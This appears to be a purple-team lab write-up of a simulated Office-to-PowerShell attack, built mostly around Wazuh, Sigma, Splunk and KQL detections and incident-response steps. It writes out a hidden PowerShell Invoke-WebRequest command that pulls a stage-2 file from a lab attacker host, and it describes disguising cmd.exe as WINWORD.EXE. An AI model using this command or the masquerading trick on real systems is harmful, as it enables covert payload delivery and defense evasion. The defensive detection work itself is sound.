# AGC-012 — Office Application Spawns PowerShell (`WINWORD.EXE` ➔ `powershell.exe` · Stage-2 Pull & Masquerading)

<p align="center">
  <img alt="Category" src="https://img.shields.io/badge/Category-02--Execution-0F766E?style=for-the-badge&labelColor=0B1220">
  <img alt="MITRE" src="https://img.shields.io/badge/MITRE-T1059.001%20%C2%B7%20T1204.002%20%C2%B7%20T1036.005-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Verdict" src="https://img.shields.io/badge/Verdict-True%20Positive-critical?style=for-the-badge&labelColor=0B1220">
  <img alt="Confidence" src="https://img.shields.io/badge/Confidence-Critical-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Methodology" src="https://img.shields.io/badge/Purple%20Team-Red%20%2B%20Blue%20Live-success?style=for-the-badge&labelColor=0B1220">
</p>

> **Role Attribution & Engineering Transparency:**  
> * **Live Red+Blue Execution, SIEM Triage & Incident Investigation:** Executed end-to-end by **Ali Hayder Fawzi (TOOSHY2)** acting as **SOC Tier-1 / Tier-2 Analyst**.  
> * **Tier-3 SIEM Infrastructure & Defensive Scripting Assistance:** The custom **Wazuh SOC Operations Dashboard** ([`docs/05-wazuh-soc-dashboard-and-rules.md`](../../../docs/05-wazuh-soc-dashboard-and-rules.md)), Tier-3 rules (`100112`, `100122`), and Blue Team automation helpers ([`Investigate-OfficeSpawn.ps1`](tools/Investigate-OfficeSpawn.ps1), [`Contain-AGC012.ps1`](tools/Contain-AGC012.ps1), and [`agc012-office-spawns-powershell.yml`](detections/agc012-office-spawns-powershell.yml)) were developed with **AI engineering assistance acting in a SOC Tier-3 / Detection Engineering role** under Ali's architectural direction, live testing, and review.

---

## 1. Executive Incident Brief & Case Metadata

| Case Attribute | Specification / Verified Value |
|:---|:---|
| **Incident ID** | `AGC-012` (`T100-012` — **Category `02-execution`, Case 2 of 8**) |
| **Primary Techniques** | `T1059.001` (PowerShell) · `T1204.002` (User Execution: Malicious File) · `T1036.005` (Masquerading: Match Legitimate Name) |
| **Supporting Techniques** | `T1105` (Ingress Tool Transfer — Stage-2 Pull from Kali) · `T1071.001` (Web Protocols: HTTP) |
| **Pyramid of Pain Level** | **Level 6 — TTPs (Tough!)** — Behavioral `Office ➔ PowerShell` genealogy + PE `OriginalFileName` integrity verification |
| **Investigating Analyst** | **Ali Hayder Fawzi (TOOSHY2)** |
| **Execution Window** | `2026-12-10` — `15:38` to `16:11 UTC` |
| **Target Endpoint** | `COMPROMISED-HOST-01` / `COMPROMISED-01` (`10.10.10.103` — `ASHFORDGROVE\michael.chen`, Wazuh Agent `004`) |
| **Adversary Host (Red)** | `EXT-ATTACKER-SIM` (`10.10.40.10:80` — hosting `/agc012-stage2.txt`) |
| **SIEM & Custom Rules** | `WAZUH-SIEM-01` (`10.10.30.10`) — Rules **`100112` (Lvl 12)** & **`100122` (Lvl 13)** |
| **Triage Verdict** | **True Positive (Confirmed Office-to-PowerShell Stage-2 Pull, Binary Masquerading & Live ASR Gap)** |
| **Triage Confidence** | **Critical** (`100%` precision — `0` false positives on benign PowerShell control, correlated across Wazuh, Sysmon EID 1/3, and Kali `http.log`) |
| **MITRE Navigator Layer** | [`AGC-012.json`](../../../MITRE-Mapping/layers/AGC-012.json) |
| **Kill-Chain Context** | ◀ [`AGC-011`](../AGC-011-browser-spawns-script/README.md) (Browser Spawns Script) · ▶ [`AGC-013`](../AGC-013-encoded-powershell/README.md) (Encoded PowerShell) |

### Executive Summary
Scenario **AGC-012** investigates one of the highest-fidelity initial-execution patterns in enterprise incident response: **an Office application spawning a hidden PowerShell child process (`WINWORD.EXE ➔ powershell.exe`) to fetch a Stage-2 payload**. Following the macro lure delivery covered in `AGC-007`, this Purple Team exercise validates the execution, network egress, masquerading, and prevention layers end-to-end:

1. **Benign Precision Control (`0 False Positives`):** Ran standard `powershell.exe -NoProfile -Command "Write-Output 'benign-ps-control-ok'"` from the user shell — verified **Rule `100112` did NOT fire**, proving zero noise on routine administrative PowerShell usage.
2. **Atomic Red Team Office Simulation + Masquerading Proof (`T1036.005`):** Because Microsoft Office is not installed on `COMPROMISED-HOST-01`, `cmd.exe` was copied to `C:\Temp\WINWORD.EXE` (transparently documented). Rather than hiding this lab constraint, **Rule `100122` (Level 13)** actively caught the PE metadata discrepancy (`Image: WINWORD.EXE` ≠ `OriginalFileName: Cmd.Exe`) in real time.
3. **Hidden PowerShell Stage-2 Pull (`T1059.001` + `T1105`):** `C:\Temp\WINWORD.EXE` (`PID 6528`) spawned `powershell.exe -NoProfile -WindowStyle Hidden` (`PID 9632`), triggering **Rule `100112` (Level 12)**. One second later (`15:51:28.428 UTC`), **Sysmon EID 3** logged `powershell.exe` connecting to `10.10.40.10:80`, corroborated at `15:51:29Z` in Kali's `/opt/attacker/logs/http.log` with `User-Agent: WindowsPowerShell/5.1.26100.9818`.
4. **Live Prevention Gap & Active Containment:** Running `Investigate-OfficeSpawn.ps1` proved **Windows Defender ASR Rule `D4F940AB-401B-4EFC-AADC-AD5F3C50688A`** (*Block all Office applications from creating child processes*) is **`False`** on `COMPROMISED-01`. `Contain-AGC012.ps1` verified `0` active processes, `0` persistence entries, and quarantined both artifacts with SHA-256 chain of custody.

---

## 2. Detection Matrix & Full End-to-End Forensic Genealogy

### Multi-Layer Validation Matrix

| Test / Event | Telemetry Source | Observed Indicator | Wazuh Rule / Result |
|:---|:---|:---|:---|
| **0. Benign Control** | Sysmon EID 1 | `powershell.exe -NoProfile -Command "...benign-ps-control-ok"` | **None (`0 FP`)** — High Precision |
| **1. Masqueraded Binary** | Sysmon EID 1 | `Image: C:\Temp\WINWORD.EXE` (`PID 6528`) vs `OrigName: Cmd.Exe` | **`100122` (Level 13 — `T1036.005`)** |
| **2. Office ➔ PowerShell** | Sysmon EID 1 | `ParentImage: C:\Temp\WINWORD.EXE` ➔ `Image: powershell.exe` (`PID 9632`, `-WindowStyle Hidden`) | **`100112` (Level 12 — `T1059.001`, `T1204.002`)** |
| **3. Stage-2 Network Pull** | Sysmon EID 3 + Kali `http.log` | `powershell.exe (9632) ➔ 10.10.40.10:80` · `GET /agc012-stage2.txt` (`WindowsPowerShell/5.1`) | **Correlated (`15:51:28.428` ➔ `15:51:29Z`)** |
| **4. ASR Prevention Audit** | `Get-MpPreference` | `D4F940AB-401B-4EFC-AADC-AD5F3C50688A` (Block Office Child Procs) | **`GAP: False`** (Remediation Defined) |

### End-to-End Process Genealogy & Red+Blue Correlation Graph

```mermaid
flowchart TB
    PS0["powershell.exe · PID 8016<br/>ASHFORDGROVE\michael.chen"]
    WW["C:\Temp\WINWORD.EXE · PID 6528<br/>OrigName: Cmd.Exe (MISMATCH!)<br/>Rule 100122 (Lvl 13 · T1036.005)"]
    PS1["powershell.exe · PID 9632<br/>-NoProfile -WindowStyle Hidden<br/>Rule 100112 (Lvl 12 · T1059.001)"]
    KALI["EXT-ATTACKER-SIM · 10.10.40.10:80<br/>GET /agc012-stage2.txt (15:51:29Z)<br/>UA: WindowsPowerShell/5.1.26100.9818"]
    OUT["C:\Windows\Temp\agc012.txt<br/>AGC-012-remote-kali-stage2-payload-verified"]

    PS0 -->|"15:51:26.771 · EID 1"| WW
    WW -->|"15:51:27.490 · EID 1"| PS1
    PS1 -->|"15:51:28.428 · EID 3 (TCP/80)"| KALI
    KALI -->|"Stage-2 Response"| OUT

    classDef parent fill:#0B1F2A,stroke:#2DD4BF,color:#CCFBF1
    classDef crit fill:#3B0D18,stroke:#F43F5E,color:#FFE4E6
    classDef net fill:#2A1D0B,stroke:#F59E0B,color:#FEF3C7
    class PS0 parent
    class WW,PS1 crit
    class KALI,OUT net
```

---

## 3. Hands-On Execution & Forensic Evidence (9 Live Captures)

### Step 1: Noise-Tuned SOC Dashboard Clean Baseline
Prior to simulation, the Tier-3 Wazuh Operations Dashboard (`https://10.10.30.10/app/dashboards#/view/agc-soc-tier1-operations-dashboard`, `Last 5 minutes`) was verified at a spotless **`0 / 0 / 0 / 0`** baseline at `15:38 UTC`:

![Wazuh Dashboard Clean Baseline](screenshots/AGC-012-1.png)
*Figure 1: `Ashford Grove SOC — Tier-1 Execution & Alert Triage Operations` dashboard (`15:38 UTC`, `Last 5 minutes`) showing a zero-noise baseline across all KPI panels before execution.*

---

### Step 2: Precision Control + Office-to-PowerShell Stage-2 Pull (Red + Blue)
On `COMPROMISED-HOST-01`, the benign control (`benign-ps-control-ok`) ran first, followed by staging `C:\Temp\WINWORD.EXE` and executing hidden PowerShell to pull `/agc012-stage2.txt` from `EXT-ATTACKER-SIM` (`10.10.40.10`):

![Office to PowerShell Execution on Victim Endpoint](screenshots/AGC-012-2.png)
*Figure 2: PowerShell on `COMPROMISED-HOST-01` (`3:51 PM`) executing the benign precision control, staging `C:\Temp\WINWORD.EXE`, launching hidden `powershell.exe` to fetch `http://10.10.40.10/agc012-stage2.txt`, and confirming `AGC-012-remote-kali-stage2-payload-verified` in `C:\Windows\Temp\agc012.txt`.*

On `EXT-ATTACKER-SIM` (`10.10.40.10`), `/opt/attacker/logs/http.log` confirmed receipt of the Stage-2 pull at `2026-12-10T15:51:29Z` with the unmistakable `WindowsPowerShell/5.1.26100.9818` User-Agent:

![Kali HTTP Sink Log Showing PowerShell User-Agent](screenshots/AGC-012-3.png)
*Figure 3: `EXT-ATTACKER-SIM` terminal (`sudo tail -n 5 /opt/attacker/logs/http.log`) confirming `GET http src=10.10.10.103 path=/agc012-stage2.txt host=10.10.40.10` with `WindowsPowerShell/5.1.26100.9818` User-Agent at `15:51:29Z`.*

---

### Step 3: Live Wazuh SOC Dashboard Alert Surge
Refreshing the dashboard (`15:55 UTC`) registered an exact, zero-noise surge (**`2` Actionable Alerts**, **`2` High/Critical**, **`2` Custom Tier-3 Rules**, **`2` Execution Alerts** — Levels **`12` and `13`**) with **`0` false positives** from the benign PowerShell control:

![Wazuh Dashboard Live Surge](screenshots/AGC-012-4.png)
*Figure 4: Wazuh SOC Operations Dashboard (`15:55 UTC`) showing KPIs jumping from `0` to `2/2/2/2`, severity spike at Levels `12` and `13`, MITRE donut (`T1036.005`, `T1059.001`, `T1204.002`), and Top Fired Rules (`100112` Lvl 12 and `100122` Lvl 13) isolated to `COMPROMISED-01`.*

---

### Step 4: Deep-Dive SIEM Alert Triage — Rule `100112` (Level 12 Critical)
Inspecting Wazuh Discover document `xpmjYKIBVudfHul7rh7h` (`wazuh-alerts-4.x-2026.12.10`) confirmed the full `WINWORD.EXE ➔ powershell.exe` execution chain:

| Wazuh / Sysmon Field | Verified Forensic Value |
|:---|:---|
| **Document ID / Index** | `xpmjYKIBVudfHul7rh7h` · `wazuh-alerts-4.x-2026.12.10` |
| **Agent / Source IP** | `004` (`COMPROMISED-01` — `10.10.10.103`) |
| **Rule ID / Level** | **`100112`** · **Level `12` (Critical)** · `firedtimes: 1` |
| **MITRE Mapping** | **`T1059.001`** (PowerShell) · **`T1204.002`** (Malicious File) |
| **Parent Process** | `C:\Temp\WINWORD.EXE` (`PID: 6528`, `ParentProcessGuid: {eb65e329-ca7e-6b1a-f401-000000002a00}`) |
| **Child Process** | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (`PID: 9632`, `OrigName: PowerShell.EXE`) |
| **Child CommandLine** | `powershell.exe -NoProfile -WindowStyle Hidden -Command "(Invoke-WebRequest -Uri http://10.10.40.10/agc012-stage2.txt -UseBasicParsing).Content \| Out-File C:\Windows\Temp\agc012.txt -Encoding utf8"` |
| **User Context** | `ASHFORDGROVE\michael.chen` (Integrity: `Medium`) |

![Wazuh Discover Sysmon Fields for Rule 100112](screenshots/AGC-012-5.png)
*Figure 5: Wazuh Discover (`xpmjYKIBVudfHul7rh7h`) highlighting Agent `004` (`10.10.10.103`), hidden PowerShell command line targeting `10.10.40.10/agc012-stage2.txt`, `parentImage: C:\Temp\WINWORD.EXE`, `image: powershell.exe`, and `ASHFORDGROVE\michael.chen`.*

![Wazuh Discover Rule 100112 Metadata](screenshots/AGC-012-6.png)
*Figure 6: Lower section of Discover document `xpmjYKIBVudfHul7rh7h` highlighting `rule.id: 100112`, `rule.level: 12`, full alert description, and automatic MITRE enrichment (`T1059.001, T1204.002`).*

---

### Step 5: Automated Genealogy, Stage-2 Egress Correlation & Live Office ASR Gap Audit
Executing **[`Investigate-OfficeSpawn.ps1`](tools/Investigate-OfficeSpawn.ps1)** (`16:09:23 UTC`) reconstructed the full chain (`8016 ➔ 6528 ➔ 9632`), flagged `T1036.005` masquerading (`Image=WINWORD.EXE != OriginalFileName=Cmd.Exe`), correlated **Sysmon EID 3** (`15:51:28.428` `powershell.exe ➔ 10.10.40.10:80`), and proved the live Defender ASR prevention gap (`D4F940AB-401B-4EFC-AADC-AD5F3C50688A: False`):

![Endpoint Genealogy, Egress & ASR Gap Audit](screenshots/AGC-012-7.png)
*Figure 7: Elevated PowerShell running `Investigate-OfficeSpawn.ps1` (`16:09:23 UTC`): showing `MASQUERADING (T1036.005)` flag, `WINWORD.EXE (PID:6528) --> powershell.exe (PID:9632)`, Sysmon EID 3 egress to `10.10.40.10:80`, and live Defender ASR gap (`Block Office Child Procs: False`).*

---

### Step 6: Active Containment, Persistence Sweep & SHA-256 Chain of Custody
Executing **[`Contain-AGC012.ps1`](tools/Contain-AGC012.ps1)** (`16:10:35 UTC`) confirmed `0` active `WINWORD.EXE` processes, `0` Run-key/Scheduled Task persistence artifacts, quarantined both files into `C:\SOC-Quarantine\AGC-012\` with SHA-256 digests, and printed the exact Office ASR hardening command:

![Active Containment & Clean State](screenshots/AGC-012-8.png)
*Figure 8: `Contain-AGC012.ps1` (`16:10:35 UTC`) confirming `0` running processes, `0` persistence artifacts, SHA-256 quarantine of `WINWORD.EXE` and `agc012.txt`, `HOST CLEAN STATE VERIFIED`, and the Defender ASR Office child-process block command.*

---

### Step 7: Detection Engineering Verification (`local_rules.xml` Live in Wazuh)
Auditing **Wazuh ➔ Server Management ➔ Rules ➔ `local_rules.xml`** (`16:11 UTC`) verified Rules **`100112` (Level 12)** and **`100122` (Level 13, `T1036.005`)** active in production:

![Wazuh Rules UI Verification](screenshots/AGC-012-9.png)
*Figure 9: Wazuh Rules Manager displaying live custom rules `100112` (Office spawns script interpreter) and `100122` (Office binary masquerading via `OriginalFileName` mismatch).*

---

## 4. Multi-SIEM Portable Detection Engineering

### 4.1 Portable Sigma Rule (YAML)
Stored at [`detections/agc012-office-spawns-powershell.yml`](detections/agc012-office-spawns-powershell.yml) (covers `WINWORD`/`EXCEL`/`POWERPNT`/`OUTLOOK`/`soffice.bin` spawning script interpreters + `T1036.005` `OriginalFileName` masquerading).

### 4.2 Splunk SPL (`index=sysmon EventCode=1`)
```spl
index=sysmon EventCode=1
| eval parent=lower(ParentImage), child=lower(Image), orig=lower(OriginalFileName)
| where (match(parent, "\\\\(winword|excel|powerpnt|outlook|soffice)\.exe$|\\\\soffice\.bin$")
         AND match(child, "\\\\(powershell|pwsh|cmd|wscript|cscript|mshta)\.exe$"))
     OR (match(child, "\\\\(winword|excel|powerpnt)\.exe$")
         AND NOT match(orig, "^(winword|excel|powerpnt)\.exe$"))
| table _time host User ParentImage ParentProcessId Image ProcessId OriginalFileName CommandLine
| sort - _time
```

### 4.3 Microsoft Sentinel / Defender for Endpoint (KQL)
```kql
DeviceProcessEvents
| where Timestamp > ago(24h)
| where (InitiatingProcessFileName in~ ("winword.exe","excel.exe","powerpnt.exe","outlook.exe","soffice.bin")
         and FileName in~ ("powershell.exe","pwsh.exe","cmd.exe","wscript.exe","cscript.exe","mshta.exe"))
     or (FileName in~ ("winword.exe","excel.exe","powerpnt.exe")
         and ProcessVersionInfoOriginalFileName !in~ ("winword.exe","excel.exe","powerpnt.exe"))
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName, ProcessVersionInfoOriginalFileName, ProcessCommandLine, SHA256
| order by Timestamp desc
```

---

## 5. NIST SP 800-61r2 Incident Response & Enterprise Hardening

```
            PHASE 1: DETECTION & ANALYSIS (T0 - 5m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
SIEM & Dashboard Triage                          Host & Egress Correlation
- Confirm Rules 100112 (Lvl 12) &                - Run Investigate-OfficeSpawn.ps1.
  100122 (Lvl 13) on Wazuh Dashboard.            - Correlate PID 6528 -> 9632 ->
- Validate 0 FP on benign PowerShell.              Sysmon EID 3 (10.10.40.10:80).
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 2: CONTAINMENT & ERADICATION (T5m - 15m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
Active Endpoint Containment                      Network & Scope Sweep
- Run Contain-AGC012.ps1:                        - Block 10.10.40.10:80 on OPNsense.
  * Confirm 0 active WINWORD procs.              - Hunt proxy/DNS logs for
  * Confirm 0 Run-key / Task entries.              WindowsPowerShell/5.1 User-Agent.
  * Quarantine files w/ SHA-256.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 3: RECOVERY & PREVENTION HARDENING
                               |
     +-------------------------+-------------------------+
     |                                                   |
Close Live Defender ASR Gap                      PowerShell & Macro Hardening
- Enforce ASR Rule D4F940AB-...                  - Enable PowerShell Constrained
  (Block all Office child processes).              Language Mode & Script Block Log.
- Block macros from Internet via GPO.            - Restrict execution from C:\Temp\.
```

> **Lab Continuity Note:** Containment safely quarantined `C:\Temp\WINWORD.EXE` and `C:\Windows\Temp\agc012.txt` while preserving `ASHFORDGROVE\michael.chen` and keeping PowerShell unobstructed for upcoming `02-execution` (`AGC-013` – `AGC-018`) scenarios.

---

## 6. SOC L1 ➔ Tier 2 Escalation Ticket

```ini
[TICKET HANDOVER: TIER 1 -> TIER 2]
Ticket ID       : INC-AGC-012
Severity / Pri  : CRITICAL (P1 - Office->PowerShell Stage-2)
Triage Verdict  : True Positive (Exec + Masquerade + Egress)
Assigned Analyst: Ali (TOOSHY2) | Shift UTC: 2026-12-10
Affected Host   : COMPROMISED-01 (10.10.10.103) \ michael.chen
Adversary Infra : EXT-ATTACKER-SIM (10.10.40.10:80)

[INCIDENT SUMMARY]
Masqueraded Office binary C:\Temp\WINWORD.EXE (PID 6528,
OrigName: Cmd.Exe) spawned hidden powershell.exe (PID 9632)
using -NoProfile -WindowStyle Hidden. PowerShell pulled
Stage-2 marker from 10.10.40.10/agc012-stage2.txt and wrote
to C:\Windows\Temp\agc012.txt.

[TRIAGE & FORENSIC EVIDENCE]
• Wazuh Alerts  : Rule 100112 (Lvl 12) & Rule 100122 (Lvl 13).
• Precision Test: Benign PowerShell control gave 0 FP hits.
• Egress Proof  : Sysmon EID 3 (15:51:28) -> Kali (15:51:29Z).
• User-Agent    : WindowsPowerShell/5.1.26100.9818 (http.log).
• Prevention Gap: Defender ASR D4F940AB-... verified FALSE.
• Containment   : 2 artifacts quarantined with SHA-256 hashes.

[ACTION ITEMS FOR TIER 2]
[ ] Block 10.10.40.10:80 at OPNsense perimeter firewall.
[ ] Hunt SIEM/proxy for WindowsPowerShell/5.1 outbound HTTP.
[ ] Enforce Defender ASR D4F940AB-401B-4EFC-AADC-... via GPO.
[ ] Enable PowerShell Script Block Logging (EID 4104) fleetwide.
[ ] Block Office macros from external/untrusted zones via GPO.
```

---

## 7. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Verified Evidence & Observation | Verdict / Confidence |
|:---|:---|:---|:---|:---|
| **Execution (`TA0002`)** | `T1059.001` | PowerShell | `WINWORD.EXE` (`PID 6528`) spawned hidden `powershell.exe` (`PID 9632`, `-NoProfile -WindowStyle Hidden`) — Wazuh Rule `100112` (Lvl 12, Doc `xpmjYKIBVudfHul7rh7h`). | **True Positive / Critical** |
| **Execution (`TA0002`)** | `T1204.002` | User Execution: Malicious File | Simulated Office document macro execution chain spawning script interpreter and writing Stage-2 output to `C:\Windows\Temp\agc012.txt`. | **True Positive / Critical** |
| **Defense Evasion (`TA0005`)** | `T1036.005` | Masquerading: Match Legitimate Name | `C:\Temp\WINWORD.EXE` carried `OriginalFileName: Cmd.Exe` — caught immediately by Wazuh Rule `100122` (Lvl 13) & `Investigate-OfficeSpawn.ps1`. | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1105` | Ingress Tool Transfer | `powershell.exe` (`PID 9632`) downloaded `/agc012-stage2.txt` from `10.10.40.10:80` via `Invoke-WebRequest` (`Sysmon EID 3` + Kali `http.log`). | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1071.001` | Application Layer: Web Protocols | Outbound HTTP GET logged at `15:51:29Z` on `EXT-ATTACKER-SIM` with `WindowsPowerShell/5.1.26100.9818` User-Agent. | **True Positive / High** |

---

## 8. Artifact & SHA-256 Chain of Custody

| Artifact / Binary | Path / Quarantine Location | SHA-256 Digest |
|:---|:---|:---|
| `WINWORD.EXE` (Quarantined) | `C:\SOC-Quarantine\AGC-012\QUARANTINED_WINWORD.EXE` (`OrigName: Cmd.Exe`) | `CCD79A7568EA9240CCD6FE124807B9D3E4DBC3A4CF92954299AC3029F4A91D02` |
| `powershell.exe` (Spawned Child) | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `D8F182560210D43BAAF767D482AD1DC1207372522E91413B9D5E515A875E552D` |
| `agc012.txt` (Quarantined) | `C:\SOC-Quarantine\AGC-012\QUARANTINED_agc012.txt` | `62EAF0041D62100E31F15DDA41C067A7D9A7A48221702133047594587980D567` |
| [`Investigate-OfficeSpawn.ps1`](tools/Investigate-OfficeSpawn.ps1) | `COMPROMISED-01:C:\SOC-Tools\` & Repo `tools/` | Blue Team Office ➔ PowerShell genealogy, EID 3 egress & ASR gap auditor |
| [`Contain-AGC012.ps1`](tools/Contain-AGC012.ps1) | `COMPROMISED-01:C:\SOC-Tools\` & Repo `tools/` | Blue Team persistence sweep + SHA-256 quarantine utility |
| [`agc012-office-spawns-powershell.yml`](detections/agc012-office-spawns-powershell.yml) | Repo `detections/` | Portable Sigma detection rule (Wazuh / Splunk / KQL compatible) |
